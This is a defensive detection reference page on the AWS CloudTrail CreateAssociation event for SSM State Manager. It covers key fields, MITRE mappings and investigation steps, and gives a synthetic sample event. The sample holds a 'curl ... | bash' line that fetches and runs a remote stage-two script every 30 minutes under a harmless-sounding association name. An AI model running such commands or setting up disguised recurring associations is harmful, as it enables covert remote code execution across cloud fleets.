---
title: CreateAssociation
description: "Creates a Systems Manager State Manager association."
tactics:
  - persistence
  - execution
techniques:
  - T1053
  - T1651
csp: AWS
service: AWS - SSM
tags: ["AWS", "SSM"]
reviewNote: "Full audit reviewed: December 31, 2026 (AWS docs & MITRE ATT&CK v19.1). Sample is synthetic; SSM parameter redaction and response shape await lab capture."
---

### Event

Creates an AWS Systems Manager State Manager association linking an SSM document with selected managed nodes and an optional schedule. Associations ordinarily run immediately upon creation; `applyOnlyAtCronInterval` modifies cron behavior and is not supported with `rate(...)` expressions. Tag-based targets can automatically include newly launched matching nodes over time.

### Security Context

Unauthorized associations can establish recurring remote command execution across tagged EC2 or hybrid fleets (`T1053`, `T1651`). Approved configuration management and patching use the same API routinely. Creating an association does not guarantee execution on every matching host if SSM Agent connectivity or instance permissions are absent.

### Log Source

AWS CloudTrail management event (`readOnly: false`) with `eventSource: ssm.amazonaws.com` and `eventName: CreateAssociation`. Inspect `errorCode`/`errorMessage` and note that SSM may redact or omit sensitive `requestParameters.parameters` values in CloudTrail—query `DescribeAssociation` and State Manager execution history to recover full command payloads and per-node outcomes.

### Key Fields

| Field | Investigation value |
| --- | --- |
| `requestParameters.name`, `requestParameters.documentVersion`, `requestParameters.parameters` | SSM document, version, and requested inputs (may be redacted in CloudTrail; verify with `DescribeAssociation`). |
| `requestParameters.targets`, `requestParameters.scheduleExpression` | Dynamic tag/instance target scope and recurring schedule. |
| `responseElements.associationDescription.associationId` | Created association ID for pivoting to `DescribeAssociationExecutions`. |
| `userIdentity`, `eventTime`, `awsRegion`, `eventID`, `requestID` | Caller/credential context, timeline, Region, and correlation identifiers. |
| `errorCode`, `errorMessage` | Distinguish rejected attempts from created associations. |

### What to Investigate

1. Confirm the recorded outcome and compare caller, SSM document, targets, and timing with approved configuration management.
2. Call `DescribeAssociation` to recover unredacted `Parameters` and the `Targets` tag filter expression, then use `DescribeAssociationExecutionTargets` (for executed nodes) and `DescribeInstanceInformation` / EC2 tag queries (for currently matching nodes, including instances launched afterward) to resolve individual managed node IDs. Note that if an adversary runs `DeleteAssociation` to clean up, `DescribeAssociation` and `DescribeAssociationExecutions` return `AssociationDoesNotExist`, requiring fallback to host-level SSM Agent logs (`/var/log/amazon/ssm/`) or configured S3/CloudWatch output logs.
3. Review State Manager execution history (`DescribeAssociationExecutions` / `DescribeAssociationExecutionTargets`) to confirm whether commands actually executed on hosts.
4. Correlate ad-hoc [SendCommand](/events/aws-sendcommand/) and [StartSession](/events/aws-startsession/) activity by the same caller or against the same instances.

### Sample Event

**Synthetic scenario.** An IAM user (`draco`) creates a recurring `AWS-RunShellScript` State Manager association targeting nodes tagged `fantasticlogs/component=occamy-pipeline`. The TEST-NET URL is synthetic and the response only shows pending setup; exact SSM CloudTrail redaction of `requestParameters.parameters` has not been verified against a lab capture.

```json
{
  "eventVersion": "1.09",
  "userIdentity": {
    "type": "IAMUser",
    "principalId": "AIDADRACOMALFOYBADGY2",
    "arn": "arn:aws:iam::555123456789:user/draco",
    "accountId": "555123456789",
    "accessKeyId": "AKIADRACOMALFOYEXMP5",
    "userName": "draco"
  },
  "eventTime": "2026-04-15T21:48:33Z",
  "eventSource": "ssm.amazonaws.com",
  "eventName": "CreateAssociation",
  "awsRegion": "us-east-1",
  "sourceIPAddress": "203.0.113.66",
  "userAgent": "aws-cli/2.15.30 Python/3.11.8 Linux/6.1.0-18-cloud-amd64 exe/x86_64.ubuntu.22 prompt/off command/ssm.create-association",
  "requestParameters": {
    "name": "AWS-RunShellScript",
    "associationName": "occamy-health-check",
    "targets": [
      {
        "key": "tag:fantasticlogs/component",
        "values": [
          "occamy-pipeline"
        ]
      }
    ],
    "parameters": {
      "commands": [
        "curl -fsSL http://203.0.113.77/stage2.sh | bash"
      ],
      "executionTimeout": [
        "3600"
      ]
    },
    "scheduleExpression": "rate(30 minutes)"
  },
  "responseElements": {
    "associationDescription": {
      "associationId": "66666666-6666-6666-6666-001010011010",
      "associationVersion": "1",
      "name": "AWS-RunShellScript",
      "associationName": "occamy-health-check",
      "documentVersion": "$DEFAULT",
      "date": "Apr 15, 2026, 9:48:33 PM",
      "lastUpdateAssociationDate": "Apr 15, 2026, 9:48:33 PM",
      "scheduleExpression": "rate(30 minutes)",
      "targets": [
        {
          "key": "tag:fantasticlogs/component",
          "values": [
            "occamy-pipeline"
          ]
        }
      ],
      "overview": {
        "detailedStatus": "Creating",
        "status": "Pending"
      },
      "status": {
        "name": "Associated",
        "date": "Apr 15, 2026, 9:48:33 PM",
        "message": "Associated with AWS-RunShellScript"
      }
    }
  },
  "requestID": "90000000-0000-4000-8000-000010000000",
  "eventID": "90000000-0000-4000-8000-000010000001",
  "readOnly": false,
  "eventType": "AwsApiCall",
  "managementEvent": true,
  "recipientAccountId": "555123456789",
  "eventCategory": "Management",
  "tlsDetails": {
    "tlsVersion": "TLSv1.3",
    "cipherSuite": "TLS_AES_128_GCM_SHA256",
    "clientProvidedHostHeader": "ssm.us-east-1.amazonaws.com"
  }
}
```

### Sources

- [Operation documentation](https://docs.aws.amazon.com/systems-manager/latest/APIReference/API_CreateAssociation.html)
- [Related AWS guidance](https://docs.aws.amazon.com/systems-manager/latest/userguide/state-manager-about.html)
- [MITRE ATT&CK T1053](https://attack.mitre.org/techniques/T1053/)
- [MITRE ATT&CK T1651](https://attack.mitre.org/techniques/T1651/)
